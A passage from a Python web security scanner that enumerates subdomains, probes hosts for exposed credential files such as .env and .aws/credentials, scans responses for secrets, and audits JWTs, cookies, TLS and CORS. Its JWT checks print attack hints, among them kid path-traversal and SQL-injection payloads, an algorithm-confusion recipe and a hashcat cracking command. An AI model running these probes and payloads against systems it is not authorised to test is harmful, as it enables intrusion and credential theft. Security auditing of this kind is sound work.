    except Exception:
        pass
    return urls_with_params

def mine_parameters(urls: list) -> list:
    """Extract unique parameter names from a list of URLs."""
    params = set()
    for url in urls:
        try:
            parsed = urlparse(url)
            if parsed.query:
                for key in parse_qs(parsed.query).keys():
                    if 2 <= len(key) <= 30 and re.match(r'^[a-zA-Z0-9_\-]+$', key):
                        params.add(key)
        except Exception:
            pass
    return sorted(params)

# ── NEW: IDN homoglyph domain check ──────────────────────────────────────────
def check_idn_homoglyphs(domain: str) -> list:
    """
    Check for common IDN lookalike domains that could be used for phishing.
    Tests a small set of high-risk substitutions.
    """
    findings = []
    base = domain.split(".")[0]
    tld  = ".".join(domain.split(".")[1:])

    subs = {
        'o': ['0', 'ο', 'о'],  # ASCII 0, Greek omicron, Cyrillic o
        'a': ['а', 'ą'],
        'e': ['е', 'ё'],
        'i': ['1', 'і', 'ı'],
        'l': ['1', 'I'],
        'c': ['с'],
    }

    candidates = set()
    for i, char in enumerate(base.lower()):
        if char in subs:
            for rep in subs[char][:1]:  # limit to 1 per char to avoid explosion
                candidate = base[:i] + rep + base[i+1:]
                candidates.add(f"{candidate}.{tld}")

    registered = []
    for candidate in list(candidates)[:8]:
        try:
            socket.gethostbyname(candidate)
            registered.append(candidate)
        except socket.gaierror:
            pass  # not registered

    if registered:
        findings.append({
            "severity": "Medium",
            "category": "idn-homoglyph",
            "title": f"IDN lookalike domain(s) registered: {', '.join(registered)}",
            "url": f"https://{domain}",
            "evidence": f"Domains resolve: {', '.join(registered)}",
            "command": "\n".join([f"dig +short A {d}" for d in registered]),
            "remediation": "Register lookalike domains defensively; monitor brand domains via cert transparency logs",
        })

    return findings

# ── v2.5 preserved helpers ────────────────────────────────────────────────────
def audit_jwt_token(token: str, source_url: str) -> list:
    findings = []
    parts = token.strip().split(".")
    if len(parts) < 2: return findings
    try:
        hdr_b64 = parts[0] + "=" * (-len(parts[0]) % 4)
        header  = json.loads(base64.urlsafe_b64decode(hdr_b64).decode("utf-8","replace"))
        payload_b64 = parts[1] + "=" * (-len(parts[1]) % 4)
        payload = json.loads(base64.urlsafe_b64decode(payload_b64).decode("utf-8","replace"))
        alg = str(header.get("alg","")).lower()
        if alg == "none":
            findings.append({"severity":"Critical","category":"jwt","type":"jwt",
                "title":"JWT alg:none — signature bypass",
                "url":source_url,"detail":"alg:none accepted","command":f'# Strip signature from JWT and set alg to none',"remediation":"Reject alg:none JWTs"})
        elif alg.startswith("hs"):
            findings.append({"severity":"Info","category":"jwt","type":"jwt",
                "title":f"JWT uses symmetric HMAC ({alg.upper()})",
                "url":source_url,"detail":f"Header: {json.dumps(header)}","command":"hashcat -a 0 -m 16500 <jwt> rockyou.txt","remediation":"Prefer RS256/ES256"})
        elif alg.startswith(("rs","es","ps")):
            # Asymmetric → classic alg-confusion: re-sign with the public key as
            # an HMAC secret and switch alg to HS256 (CVE-2016-5431 class).
            findings.append({"severity":"Medium","category":"jwt","type":"jwt",
                "title":f"JWT alg-confusion surface ({alg.upper()}) — test RS→HS downgrade",
                "url":source_url,"detail":f"Header alg={alg}; if the server also accepts HS256, sign with the leaked/served public key as the HMAC secret.",
                "command":"# fetch the public key (jwks_uri / .pem), then:\n# jwt_tool <jwt> -X k -pk public.pem   (or python-jwt HS256 with pubkey bytes)",
                "remediation":"Pin the expected algorithm server-side; never let the token's own header choose RS vs HS."})
        # kid / jku / x5u header injection surface (CVE-2018-0114 class).
        kid = header.get("kid")
        if kid is not None:
            findings.append({"severity":"Low","category":"jwt","type":"jwt",
                "title":"JWT 'kid' header present — test path traversal / SQLi key injection",
                "url":source_url,"detail":f"kid={kid!r}. If kid selects a key file/row, try ../../dev/null + empty sig, or SQLi to control the key.",
                "command":"# kid: '../../../dev/null' with empty HMAC secret; or kid SQLi 'x' UNION SELECT 'key'--",
                "remediation":"Treat kid as an opaque allow-listed id; never use it in a path or query."})
        for hdr_key, label in (("jku","jku"),("x5u","x5u")):
            if header.get(hdr_key):
                findings.append({"severity":"High","category":"jwt","type":"jwt",
                    "title":f"JWT '{label}' header set — remote key / SSRF injection surface",
                    "url":source_url,"detail":f"{label}={header.get(hdr_key)!r}. If the server fetches this URL for the verification key, point it at an attacker-hosted JWKS to forge any token.",
                    "command":f"# host your own JWKS, set {label} to it, re-sign; also test SSRF to internal hosts",
                    "remediation":f"Remove {label} support or allow-list a single trusted key URL."})
        sensitive_keys = [k for k in payload.keys() if any(w in k.lower() for w in ["pass","secret","priv","email","role","admin"])]
        if sensitive_keys:
            findings.append({"severity":"Low","category":"jwt","type":"jwt",
                "title":f"JWT exposes sensitive claims: {', '.join(sensitive_keys[:4])}",
                "url":source_url,"detail":f"Claims: {', '.join(sensitive_keys)}","command":"","remediation":"Don't store secrets in JWT payload"})
    except Exception: pass
    return findings

def audit_cookie(name: str, value: str, raw_cookie_str: str, base_url: str) -> list:
    findings = []
    parts  = [p.strip() for p in raw_cookie_str.split(";")]
    attrs  = {p.split("=")[0].lower(): (p.split("=")[1] if "=" in p else True) for p in parts}
    is_session = any(k in name.lower() for k in ["sess","auth","token","jwt","id","login","user","csrf"])
    if "secure" not in attrs and base_url.startswith("https:"):
        findings.append({"severity":"Medium" if is_session else "Low","category":"cookies",
            "title":f"Cookie '{name}' lacks Secure flag","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Add Secure attribute"})
    if is_session and "httponly" not in attrs:
        findings.append({"severity":"Medium","category":"cookies",
            "title":f"Cookie '{name}' lacks HttpOnly flag (XSS risk)","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Add HttpOnly attribute"})
    if "samesite" not in attrs:
        findings.append({"severity":"Low","category":"cookies",
            "title":f"Cookie '{name}' lacks SameSite attribute","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Set SameSite=Lax or Strict"})
    return findings

def audit_dns_security(domain: str) -> list:
    findings = []
    if not HAS_DNS: return findings
    txt_records, dmarc_records, caa_records = [], [], []
    try:
        for r in dns.resolver.resolve(domain,"TXT"): txt_records.append(str(r).strip('"'))
    except Exception: pass
    try:
        for r in dns.resolver.resolve(f"_dmarc.{domain}","TXT"): dmarc_records.append(str(r).strip('"'))
    except Exception: pass
    try:
        for r in dns.resolver.resolve(domain,"CAA"): caa_records.append(str(r))
    except Exception: pass
    spf = [t for t in txt_records if "v=spf1" in t]
    if not spf:
        findings.append({"severity":"Low","category":"dns-sec","title":f"DNS: Missing SPF record on {domain}","url":f"dns://{domain}","evidence":"No SPF found","command":f"dig +short TXT {domain}","remediation":"Publish SPF TXT record"})
    elif "+all" in spf[0]:
        findings.append({"severity":"Medium","category":"dns-sec","title":"DNS: Insecure SPF +all allows any sender","url":f"dns://{domain}","evidence":spf[0],"command":f"dig +short TXT {domain}","remediation":"Change to -all"})
    if not dmarc_records:
        findings.append({"severity":"Low","category":"dns-sec","title":f"DNS: Missing DMARC record","url":f"dns://_dmarc.{domain}","evidence":"No DMARC found","command":f"dig +short TXT _dmarc.{domain}","remediation":"Publish DMARC record"})
    else:
        dm = dmarc_records[0]
        if "p=none" in dm:
            findings.append({"severity":"Info","category":"dns-sec","title":"DNS: DMARC p=none (monitor only)","url":f"dns://_dmarc.{domain}","evidence":dm,"command":f"dig +short TXT _dmarc.{domain}","remediation":"Advance to p=quarantine or p=reject"})
    if not caa_records:
        findings.append({"severity":"Info","category":"dns-sec","title":f"DNS: CAA record not configured","url":f"dns://{domain}","evidence":"No CAA records","command":f"dig +short CAA {domain}","remediation":"Configure CAA records"})
    return findings

def deep_fingerprint_tech(url: str, hdrs: dict, html_text: str = "") -> list:
    h = norm_headers(hdrs)
    tech = set()
    if h.get("server"): tech.add(f"Server: {h.get('server')}")
    if h.get("cf-ray") or h.get("server","") == "cloudflare": tech.add("Cloudflare CDN & WAF")
    if h.get("x-vercel-id"): tech.add("Vercel Edge Platform")
    if h.get("x-amz-request-id"): tech.add("AWS")
    if h.get("x-powered-by"): tech.add(f"Powered-By: {h.get('x-powered-by')}")
    if html_text:
        if "__NEXT_DATA__" in html_text or "/_next/" in html_text:
            m = re.search(r'content=["\']Next\.js\s*([0-9\.]+)["\']', html_text)
            tech.add(f"Next.js{' v'+m.group(1) if m else ''}")
        elif "react" in html_text.lower() or "data-reactroot" in html_text: tech.add("React.js")
        if "vue" in html_text.lower() and "__vue" in html_text: tech.add("Vue.js")
        if "angular" in html_text.lower() and "ng-" in html_text: tech.add("Angular")
        if "tailwind" in html_text.lower() or "items-center" in html_text: tech.add("Tailwind CSS")
        if "authjs" in html_text.lower() or "__host-authjs" in str(hdrs).lower(): tech.add("Auth.js")
        if "sentry" in html_text.lower(): tech.add("Sentry")
        if "google-analytics.com" in html_text or "googletagmanager.com" in html_text: tech.add("Google Analytics/GTM")
        if "stripe.com/v3" in html_text: tech.add("Stripe Payments")
        if "intercom" in html_text.lower(): tech.add("Intercom")
    return sorted(list(tech))

OAUTH_REDIRECT_PATTERN = re.compile(r"""(?:['"])([^"'\s]*(?:callbackUrl|redirect_uri|redirect_url|return_to|next|returnTo)[^"'\s]*|/api/auth/callback/[a-zA-Z0-9_\-]+|[a-zA-Z0-9_\-]+\.apps\.googleusercontent\.com)(?:['"])""")
API_ENDPOINT_PATTERN  = re.compile(r'["\'](/(?:api|v[0-9]|rest|graphql|admin|auth|oauth|user|webhook|settings|config)[a-zA-Z0-9_\-/\.]+[\?a-zA-Z0-9_\-=&]*)["\']')

def extract_oauth_and_redirects(js_text: str) -> list:
    results = set()
    for m in OAUTH_REDIRECT_PATTERN.finditer(js_text):
        for g in m.groups():
            if g and len(g) > 4: results.add(g.strip())
    return sorted(list(results))

def extract_endpoints_from_js(text: str) -> list:
    endpoints = set()
    for m in API_ENDPOINT_PATTERN.finditer(text):
        path = m.group(1).strip()
        if len(path) > 4 and not path.endswith(".js") and not path.endswith(".css"): endpoints.add(path)
    return sorted(endpoints)

def extract_nextjs_routes_and_chunks(base_url: str, html_text: str) -> tuple:
    routes, chunks = set(), set()
    try:
        manifest_url = None
        build_id_m = re.search(r'"buildId"\s*:\s*"([a-zA-Z0-9_\-]+)"', html_text)
        if build_id_m:
            bid = build_id_m.group(1)
            manifest_url = f"{base_url.rstrip('/')}/_next/static/{bid}/_buildManifest.js"
        else:
            m = re.search(r'src=["\']([^"\']+/_buildManifest\.js[^"\']*)["\']', html_text)
            if m: manifest_url = urljoin(base_url, m.group(1))
        if manifest_url:
            status, _, body = http_get(manifest_url, timeout=8)
            if status == 200:
                m_text = body.decode("utf-8","replace")
                for r in re.findall(r'["\'](/[^"\']*)["\']\s*:\s*\[', m_text):
                    if not r.startswith("/_"): routes.add(r)
                for c in re.findall(r'["\'](static/chunks/[^"\']+\.js)["\']', m_text):
                    chunks.add(f"{base_url.rstrip('/')}/_next/{c}")
    except Exception: pass
    return sorted(routes), sorted(chunks)

def enum_subdomains_crtsh(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://crt.sh/?q=%.{domain}&output=json", timeout=20)
        if status == 200:
            for entry in json.loads(body):
                for n in entry.get("name_value","").split("\n"):
                    n = n.strip().lstrip("*.")
                    if n.endswith(f".{domain}") or n == domain: subs.add(n.lower())
    except Exception: pass
    return subs

def enum_subdomains_hackertarget(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://api.hackertarget.com/hostsearch/?q={domain}", timeout=10)
        if status == 200:
            for line in body.decode("utf-8","replace").splitlines():
                if "," in line:
                    host = line.split(",")[0].strip().lower()
                    if host.endswith(f".{domain}") or host == domain: subs.add(host)
    except Exception: pass
    return subs

def enum_subdomains_alienvault(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://otx.alienvault.com/api/v1/indicators/domain/{domain}/passive_dns", timeout=12)
        if status == 200:
            for entry in json.loads(body).get("passive_dns",[]):
                h = entry.get("hostname","").strip().lower()
                if h.endswith(f".{domain}") or h == domain: subs.add(h)
    except Exception: pass
    return subs

def enum_subdomains_anubis(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://jldc.me/anubis/subdomains/{domain}", timeout=10)
        if status == 200:
            for s in json.loads(body):
                s = s.strip().lower()
                if s.endswith(f".{domain}") or s == domain: subs.add(s)
    except Exception: pass
    return subs

def enum_subdomains_rapiddns(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://rapiddns.io/subdomain/{domain}?full=1", timeout=12)
        if status == 200:
            for m in re.finditer(rf'<td>([a-zA-Z0-9_\-\.]+\.{re.escape(domain)})</td>', body.decode("utf-8","replace")):
                subs.add(m.group(1).lower())
    except Exception: pass
    return subs

def enum_subdomains_securitytrails(domain: str, api_key: str) -> set:
    subs = set()
    if not api_key: return subs
    try:
        status, _, body = http_get(f"https://api.securitytrails.com/v1/domain/{domain}/subdomains",headers={"APIKEY":api_key},timeout=15)
        if status == 200:
            for s in json.loads(body).get("subdomains",[]): subs.add(f"{s}.{domain}")
    except Exception: pass
    return subs

def enum_subdomains_subfinder(domain: str) -> set:
    """Use subfinder if it's on PATH — far more thorough than the passive web
    sources. Silent-fails if the binary is missing or errors out."""
    subs = set()
    exe = shutil.which("subfinder")
    if not exe:
        return subs
    try:
        r = subprocess.run([exe, "-d", domain, "-all", "-silent"],
                           capture_output=True, text=True, timeout=120)
        for line in r.stdout.splitlines():
            h = line.strip().lower()
            if h.endswith("." + domain) or h == domain:
                subs.add(h)
    except Exception:
        pass
    return subs

def enum_subdomains_amass(domain: str) -> set:
    """Passive amass if present (quick, no brute force)."""
    subs = set()
    exe = shutil.which("amass")
    if not exe:
        return subs
    try:
        r = subprocess.run([exe, "enum", "-passive", "-d", domain, "-silent"],
                           capture_output=True, text=True, timeout=180)
        for line in r.stdout.splitlines():
            h = line.strip().lower()
            if h.endswith("." + domain) or h == domain:
                subs.add(h)
    except Exception:
        pass
    return subs

def enum_subdomains(domain: str, api_key: str = "") -> list:
    # Run every source CONCURRENTLY, each isolated with its own timeout, so one
    # slow/hanging source (crt.sh is the usual culprit) can't stall the rest.
    sources = {
        "crt.sh":       lambda: enum_subdomains_crtsh(domain),
        "HackerTarget": lambda: enum_subdomains_hackertarget(domain),
        "AlienVault":   lambda: enum_subdomains_alienvault(domain),
        "Anubis":       lambda: enum_subdomains_anubis(domain),
        "RapidDNS":     lambda: enum_subdomains_rapiddns(domain),
    }
    if shutil.which("subfinder"):
        sources["subfinder"] = lambda: enum_subdomains_subfinder(domain)
    if shutil.which("amass"):
        sources["amass"] = lambda: enum_subdomains_amass(domain)
    if api_key:
        sources["SecurityTrails"] = lambda: enum_subdomains_securitytrails(domain, api_key)

    console.print("  → " + " + ".join(sources.keys()))
    subs = set()
    done = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=len(sources)) as ex:
        futs = {ex.submit(fn): name for name, fn in sources.items()}
        try:
            for fut in concurrent.futures.as_completed(futs, timeout=200):
                name = futs[fut]
                try:
                    got = fut.result() or set()
                    subs |= got
                    done.append(f"{name}:{len(got)}")
                    console.print(f"  ✓ {name} ({len(got)}) — running total {len(subs)}")
                except Exception:
                    done.append(f"{name}:x")
        except concurrent.futures.TimeoutError:
            # Global safety net: return whatever the finished sources gave us.
            console.print("  ! some subdomain sources timed out — using partial results")
    if domain not in subs:
        subs.add(domain)
    console.print(f"  Found {len(subs)} subdomain(s) [{', '.join(done)}]")
    return sorted(subs)

def _resolve_one(host: str) -> dict:
    rec = {"A":[],"CNAME":[],"MX":[],"live":False}
    try:
        if HAS_DNS:
            for rtype in ("A","CNAME","MX"):
                try:
                    for r in dns.resolver.resolve(host, rtype): rec[rtype].append(str(r))
                    if rtype == "A": rec["live"] = True
                except Exception: pass
        else:
            ip = socket.gethostbyname(host)
            rec["A"].append(ip); rec["live"] = True
    except Exception: pass
    return rec

def resolve_dns(hosts: list) -> dict:
    results = threaded_map(_resolve_one, hosts, label="dns")
    return {host: rec for host, rec in results if rec is not None}

def check_dns_takeover(host: str, cnames: list) -> Optional[dict]:
    for cname in cnames:
        for svc, fingerprint in TAKEOVER_FINGERPRINTS.items():
            if svc in cname:
                try:
                    _, _, body = http_get(f"https://{host}", timeout=8)
                    if fingerprint.lower() in body.decode("utf-8","replace").lower():
                        return {"host":host,"cname":cname,"service":svc,"fingerprint":fingerprint,"command":f'curl -si "https://{host}"'}
                except Exception: pass
    return None

def _check_live_one(host: str):
    for scheme in ("https","http"):
        url = f"{scheme}://{host}"
        try:
            status, hdrs, body = http_get(url, follow=True, timeout=8)
            h = norm_headers(hdrs)
            return {"host":host,"url":url,"status":status,"server":h.get("server",""),
                    "powered_by":h.get("x-powered-by",""),"redirect":h.get("location","")}
        except Exception:
            continue
    return None

def check_live(hosts: list) -> list:
    results = threaded_map(_check_live_one, hosts, label="live")
    return [r for _, r in results if r]


# ══════════════════════════════════════════════════════════════════════════════
# v5.3 — CONTENT DISCOVERY (hidden folders / files) + body secret extraction
# A high-signal wordlist aimed at HIDDEN & SENSITIVE content (where P1 creds live),
# not a full dirbust. 404-baseline aware, threaded. Runs per live host so the whole
# subdomain surface is covered, not just the homepage.
# ══════════════════════════════════════════════════════════════════════════════
CONTENT_DIRS = [
    "admin","administrator","api","api/v1","api/v2","app","apps","auth","backup","backups",
    "bin","build","cgi-bin","config","console","dashboard","data","db","debug","dev","dist",
    "docs","download","downloads","export","files","git","includes","internal","invoices",
    "lib","log","logs","management","manager","media","migrations","monitoring","node_modules",
    "old","panel","phpmyadmin","adminer","portal","private","prod","public","release","reports",
    "rest","scripts","secure","secret","secrets","server-status","services","settings","setup",
    "sql","src","staging","static","storage","store","swagger","system","temp","test","tests",
    "tmp","tools","upload","uploads","user","users","vendor","web","webadmin","wp-admin",
    "wp-content","wp-includes",".git",".svn",".well-known",".aws",".vscode",".idea",
    "actuator","actuator/env","actuator/health","jolokia","metrics","env","configprops",
]
CONTENT_FILES = [
    ".env",".env.local",".env.dev",".env.prod",".env.production",".env.backup",".env.save",
    ".env.old",".env.bak","env.js","config.js","config.json","config.yml","config.yaml",
    "config.php","configuration.php","settings.py","settings.json","local.settings.json",
    "appsettings.json","appsettings.Development.json","web.config","wp-config.php","wp-config.php.bak",
    "docker-compose.yml","docker-compose.yaml","Dockerfile",".dockercfg",".dockerconfigjson",
    "package.json","composer.json","composer.lock",".npmrc",".yarnrc","yarn.lock",
    "credentials","credentials.json","secrets.json","secret.json","service-account.json",
    "firebase.json",".firebaserc","gcp-credentials.json","aws-credentials",".aws/credentials",
    "backup.sql","dump.sql","database.sql","db.sql","db_backup.sql","data.sql","mysql.sql",
    "backup.zip","backup.tar.gz","backup.tar","site.zip","www.zip","web.zip","app.zip","public.zip",
    ".DS_Store",".git/config",".git/HEAD",".gitignore",".gitlab-ci.yml",".travis.yml",
    "robots.txt","sitemap.xml","crossdomain.xml","phpinfo.php","info.php","test.php","debug.php",
    "debug.log","error.log","access.log","npm-debug.log","id_rsa","id_rsa.pub",".htpasswd",".htaccess",
    "swagger.json","swagger.yaml","openapi.json","openapi.yaml","api-docs","graphql","server.js",
    ".env.example","Makefile","Procfile","terraform.tfstate",".terraform/terraform.tfstate",
]
# backup/leak extensions applied to a few seed names
_BACKUP_SEEDS = ["index","config","app","application","main","backup","db","database","www",
                 "site","admin","web","server","settings","users","dump"]
_BACKUP_EXTS  = [".bak",".old",".zip",".tar.gz",".sql",".save",".orig",".txt",".swp","~",".1"]


def _content_candidates(extra_dirs=None) -> list:
    out = []
    for d in CONTENT_DIRS + (extra_dirs or []):
        out.append("/" + d.strip("/") + "/")
    for f in CONTENT_FILES:
        out.append("/" + f.lstrip("/"))
    for seed in _BACKUP_SEEDS:
        for ext in _BACKUP_EXTS:
            out.append(f"/{seed}{ext}")
    seen, uniq = set(), []
    for p in out:
        if p not in seen:
            seen.add(p); uniq.append(p)
    return uniq


def scan_body_secrets(url: str, body: bytes) -> list:
    """Run the secret regexes over ANY response body (env/config/backup/JS),
    returning masked findings — this is what turns a discovered file into a P1."""
    findings = []
    try:
        text = body.decode("utf-8", "replace")
    except Exception:
        return findings
    if len(text) > 400000:
        text = text[:400000]
    seen = set()
    for name, pat in JS_SECRET_PATTERNS.items():
        if name == "Internal IP":               # low value on its own
            continue
        for match in re.findall(pat, text):
            tok = _longest_token(match)
            if not tok or len(tok) < 8 or tok in seen:
                continue
            seen.add(tok)
            masked = tok[:4] + "***" + tok[-4:] if len(tok) > 12 else "***"
            findings.append({"severity": "High", "category": "exposed-credential",
                "title": f"Exposed credential: {name}",
                "url": url,
                "evidence": f"{name} found in {url} (MASKED): {masked}",
                "command": f'curl -s "{url}"   # locate the {name} and validate it',
                "remediation": f"Rotate the {name} immediately; remove it from the served file; move secrets to a vault/env."})
            if len(findings) >= 12:
                return findings
    return findings


def discover_content(base_url: str, extra_dirs=None, max_candidates: int = 500) -> dict:
    """Brute-force hidden folders/files on one host. 404-baseline aware.

    Returns {"findings":[...], "hits":[(path,status,len)], "forbidden":[urls]}.
    Sensitive 200 bodies are scanned for secrets (exposed-credential findings)."""
    base = base_url.rstrip("/")
    rnd = "/zz" + "".join(random.choices(string.ascii_lowercase, k=16)) + "zz/"
    base_sig, base_status = None, None
    try:
        bs, _bh, bb = http_get(base + rnd, follow=False, timeout=8)
        base_status, base_sig = bs, _norm_body(bb)
    except Exception:
        pass
    cands = _content_candidates(extra_dirs)[:max_candidates]

    def _probe(path):
        url = base + path
        try:
            st, hdrs, body = http_get(url, follow=False, timeout=8)
        except Exception:
            return None
        if st in (404, 410) or st >= 500:
            return None
        sig = _norm_body(body)
        if base_sig and sig == base_sig and (base_status is None or st == base_status):
            return None                               # same as catch-all 404 page
        ct = norm_headers(hdrs).get("content-type", "")
        return {"path": path, "url": url, "status": st, "len": len(body or b""),
                "ct": ct, "body": body if st == 200 else b""}

    results = [r for _, r in threaded_map(_probe, cands, label="content") if r]
    findings, hits, forbidden = [], [], []
    for r in results:
        hits.append((r["path"], r["status"], r["len"]))
        if r["status"] in (401, 403):
            forbidden.append(r["url"])
        # sensitive 200 non-HTML → exposure + secret scan
        if r["status"] == 200 and r["len"] > 0 and not is_html(r["ct"], r["body"]):
            sev = endpoint_severity(r["url"])
            findings.append({"severity": sev if sev != "Info" else "Low", "category": "exposure",
                "title": f"Hidden file/dir exposed: {r['path']}",
                "url": r["url"],
                "evidence": f"HTTP 200, {r['len']} bytes, {r['ct']} (distinct from the 404 page).",
                "command": f'curl -si "{r["url"]}"',
                "remediation": "Remove from webroot or require auth; verify it exposes no secrets/source/data."})
            findings.extend(scan_body_secrets(r["url"], r["body"]))
    return {"findings": findings, "hits": hits, "forbidden": forbidden}

def _sweep_one(base_url: str, path: str):
    url = base_url.rstrip("/") + path
    try:
        status, hdrs, body = http_get(url, follow=False, timeout=8)
        h = norm_headers(hdrs); ct = h.get("content-type","")
        if status == 200 and not is_html(ct, body):
            body_text = body[:300].decode("utf-8","replace")
            if len(body_text.strip()) < 5: return ("pass", f"{url} → 200 (empty)")
            if path.startswith("/.git/HEAD") and not body_text.startswith("ref:"): return ("pass", f"{url} → 200 (not git)")
            if path.startswith("/.git/config") and "[core]" not in body_text: return ("pass", f"{url} → 200 (not git)")
            if path.startswith("/.env") and ("=" not in body_text or "{" in body_text[:50]): return ("pass", f"{url} → 200 (not env)")
            return ("find", {"url":url,"status":status,"content_type":ct,
                             "snippet":body_text.replace("\n"," ").strip()[:180],
                             "command":f'curl -si --noproxy "*" "{url}"'})
        elif status in (401,403):
            is_waf, _ = is_waf_challenge(status, hdrs, body)
            return ("pass", f"{url} → {status}" + (" (WAF block)" if is_waf else " (auth/blocked)"))
        else:
            return ("pass", f"{url} → {status}")
    except Exception:
        return ("pass", f"{url} → error")

def sweep_endpoints(base_url: str) -> tuple:
    findings, passed = [], []
    results = threaded_map(lambda p: _sweep_one(base_url, p), SENSITIVE_PATHS, label="sweep")
    for _, res in results:
        if not res: continue
        kind, val = res
        (findings if kind == "find" else passed).append(val)
    return findings, passed

def check_headers(base_url: str) -> tuple:
    findings, passed = [], []
    try:
        status, hdrs, _ = http_get(base_url, timeout=8)
        h = norm_headers(hdrs)
        for hdr, (sev, impact) in REQUIRED_HEADERS.items():
            val = h.get(hdr,"")
            if not val:
                findings.append({"severity":sev,"header":hdr,"url":base_url,"evidence":f"Header '{hdr}' missing | Impact: {impact}","command":f'curl -sI "{base_url}"',"remediation":"Add via Cloudflare Transform Rule or web server config"})
            else:
                passed.append(f"{hdr}: {val[:60]}")
        # CSP analysis
        csp = h.get("content-security-policy","")
        if csp:
            directives = {}
            for part in csp.split(";"):
                tokens = part.strip().split()
                if tokens: directives[tokens[0].lower()] = tokens[1:]
            script_vals = directives.get("script-src", directives.get("default-src",[]))
            has_nonce = any("nonce-" in v for v in script_vals) or "'strict-dynamic'" in csp
            if "'unsafe-eval'" in script_vals:
                findings.append({"severity":"Low" if has_nonce else "Medium","header":"CSP-unsafe-eval","url":base_url,"evidence":f"unsafe-eval in script-src","command":f'curl -sI "{base_url}"',"remediation":"Remove unsafe-eval; use wasm-unsafe-eval for WASM"})
            if "'unsafe-inline'" in script_vals and not has_nonce:
                findings.append({"severity":"Medium","header":"CSP-unsafe-inline","url":base_url,"evidence":"unsafe-inline without nonce in script-src","command":f'curl -sI "{base_url}"',"remediation":"Use nonces or hashes instead of unsafe-inline"})
        server = h.get("server","")
        if server and any(c.isdigit() for c in server):
            findings.append({"severity":"Low","header":"server-version","url":base_url,"evidence":f"Server: {server}","command":f'curl -sI "{base_url}"',"remediation":"Strip version from Server header"})
    except Exception as e:
        passed.append(f"Header check error: {e}")
    return findings, passed

def check_tls(host: str) -> tuple:
    findings, passed = [], []
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host,443), timeout=10) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as s:
                cert = s.getpeercert()
                not_after = cert.get("notAfter","")
                if not_after:
                    exp = datetime.datetime.strptime(not_after, "%b %d %H:%M:%S %Y %Z")
                    days = (exp - datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)).days
                    if days < 30:
                        findings.append({"severity":"High","check":"cert-expiry","host":host,"detail":f"Certificate expires in {days} days","command":f"echo | openssl s_client -connect {host}:443 2>/dev/null | openssl x509 -noout -dates"})
                    else:
                        passed.append(f"TLS cert valid {days} days")
                cipher = s.cipher()
                passed.append(f"Cipher: {cipher[0]}/{cipher[1]}")
                if cipher[0] and any(w in cipher[0].upper() for w in ["RC4","DES","NULL","EXPORT","MD5"]):
                    findings.append({"severity":"High","check":"weak-cipher","host":host,"detail":f"Weak cipher: {cipher[0]}","command":"","remediation":"Disable weak ciphers"})
    except Exception as e:
        passed.append(f"TLS error: {e}")
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", DeprecationWarning)
        for ver_name, attr in [("TLS 1.0","TLSv1"),("TLS 1.1","TLSv1_1")]:
            ver = getattr(ssl.TLSVersion, attr, None)
            if ver is None: passed.append(f"{ver_name}: not testable"); continue
            try:
                ctx2 = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                ctx2.check_hostname = False; ctx2.verify_mode = ssl.CERT_NONE
                ctx2.minimum_version = ver; ctx2.maximum_version = ver
                with socket.create_connection((host,443), timeout=8) as sock:
                    with ctx2.wrap_socket(sock, server_hostname=host):
                        findings.append({"severity":"High","check":"legacy-tls","host":host,"detail":f"{host} accepts {ver_name}","command":f"openssl s_client -connect {host}:443 -{attr.lower()}","remediation":"Set min TLS to 1.2"})
            except ssl.SSLError: passed.append(f"{ver_name}: rejected ✓")
            except Exception as e: passed.append(f"{ver_name}: {e}")
    return findings, passed

def check_cors(base_url: str, test_origins: list) -> list:
    """Reflected-origin CORS audit — FP-hardened.

    Correctness rules (the v5.2.1 fix for the 'reflects its own origin = High'
    false-positive storm):
      • EXACT match only (acao == origin), not substring — so 'https://site'
        does not 'match' 'https://site.evil.com'.
      • SAME-ORIGIN reflection (acao == the target's own origin) is NORMAL and is
        never reported.
      • Results are DEDUPED into at most one finding per class (arbitrary-foreign,
        null, wildcard) per URL — not one per origin.
      • A reflected foreign origin + credentials is only *potentially* High and is
        labelled 'needs sensitive-data confirmation' — a health/empty/public
        endpoint is explicitly called out as not reportable.
    """
    from urllib.parse import urlsplit
    p = urlsplit(base_url)
    own = f"{p.scheme}://{p.netloc}".lower()
    findings = []
    reflected_foreign, null_creds, wildcard, wildcard_creds = [], False, False, False
    body_len = 0
    for origin in test_origins:
        try:
            _, hdrs, body = http_get(base_url, headers={"Origin": origin}, timeout=8)
        except Exception:
            continue
        h = norm_headers(hdrs)
        acao = (h.get("access-control-allow-origin", "") or "").strip()
        acac = "true" in (h.get("access-control-allow-credentials", "") or "").lower()
        if not acao:
            continue
        body_len = max(body_len, len(body or b""))
        if acao == "*":
            wildcard = True; wildcard_creds = wildcard_creds or acac
            continue
        if acao.lower() == origin.lower():
            if origin.lower() == own:
                continue                      # same-origin reflection = normal, NOT a bug
            if origin == "null":
                null_creds = null_creds or acac
            else:
                reflected_foreign.append((origin, acac))

    if reflected_foreign:
        creds = any(c for _, c in reflected_foreign)
        origins_list = ", ".join(o for o, _ in reflected_foreign[:6])
        tiny = body_len <= 64
        if creds:
            sev = "High"
            note = ("Server reflects ARBITRARY foreign origins with "
                    "Access-Control-Allow-Credentials:true → cross-origin theft of "
                    "authenticated data — BUT only reportable if THIS endpoint returns "
                    "credentialed/sensitive content. "
                    + ("This response body is tiny/empty (likely a health/stub endpoint) → "
                       "confirm on a data-returning authenticated endpoint before reporting."
                       if tiny else
                       "Confirm it returns per-user/sensitive data (not public content)."))
        else:
            sev = "Low"
            note = ("Reflects arbitrary foreign origins WITHOUT credentials — limited impact "
